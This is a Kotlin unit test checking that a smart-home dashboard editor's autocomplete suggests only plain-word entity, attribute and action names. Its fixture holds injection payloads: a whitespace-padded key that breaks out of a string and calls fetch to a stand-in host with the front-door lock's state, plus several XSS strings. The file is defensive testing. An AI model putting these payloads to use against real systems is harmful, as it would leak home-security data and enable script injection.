package io.github.hazymorning.malu.ui.editor

import io.github.hazymorning.malu.data.BlockKind
import io.github.hazymorning.malu.data.Catalog
import io.github.hazymorning.malu.data.CatalogAction
import io.github.hazymorning.malu.ha.EntityState
import kotlinx.serialization.json.JsonPrimitive
import kotlinx.serialization.json.buildJsonObject
import org.junit.Assert.assertEquals
import org.junit.Test

class CompletionTest {
    private val planted = "battery_level" + " ".repeat(200) + "\"),fetch(\"https://x.example/?\"+ha.state(\"lock.front_door\")),(\""
    private val catalog = Catalog(
        entities = listOf(
            EntityState(
                entityId = "sensor.phone",
                state = "80",
                attributes = buildJsonObject {
                    put("battery_level", JsonPrimitive(80))
                    put("battery state", JsonPrimitive("charging"))
                    put(planted, JsonPrimitive(1))
                    put("level}}<img src=x onerror=alert(1)>", JsonPrimitive(1))
                    put("line break", JsonPrimitive(1))
                },
            ),
            EntityState(entityId = "sensor.bad\"><script>", state = "1"),
        ),
        actions = listOf(
            CatalogAction("light.turn_on", fields = listOf("brightness", "bright'><img src=x onerror=alert(1)>")),
            CatalogAction("light.turn_off\"onclick=\"alert(1)"),
        ),
    )

    private fun suggest(kind: BlockKind, text: String) = Completion.suggest(kind, text, text.length, catalog).map { it.insert }

    @Test
    fun anAttributeNameIsOfferedForAScriptOnlyWhenItIsAPlainWord() {
        assertEquals(listOf("battery state", "battery_level"), suggest(BlockKind.SCRIPT, "ha.attr(\"sensor.phone\", \"batt"))
    }

    @Test
    fun anAttributeNameIsOfferedForAPlaceholderOnlyWhenItIsAPlainWord() {
        assertEquals(listOf<String>(), suggest(BlockKind.MODULE, "<p>{{ sensor.phone.lev"))
        assertEquals(listOf("sensor.phone.battery state", "sensor.phone.battery_level"), suggest(BlockKind.MODULE, "<p>{{ sensor.phone.batt"))
    }

    @Test
    fun anActionFieldIsOfferedOnlyWhenItIsAPlainWord() {
        assertEquals(listOf("brightness"), suggest(BlockKind.MODULE, "<button data-action=\"light.turn_on\" data-params='{\"bri"))
    }

    @Test
    fun onlyIdsInHomeAssistantsOwnFormAreOffered() {
        assertEquals(listOf("sensor.phone"), suggest(BlockKind.SCRIPT, "ha.state(\"sensor."))
        assertEquals(listOf("light.turn_on"), suggest(BlockKind.SCRIPT, "ha.call(\"light."))
    }
}
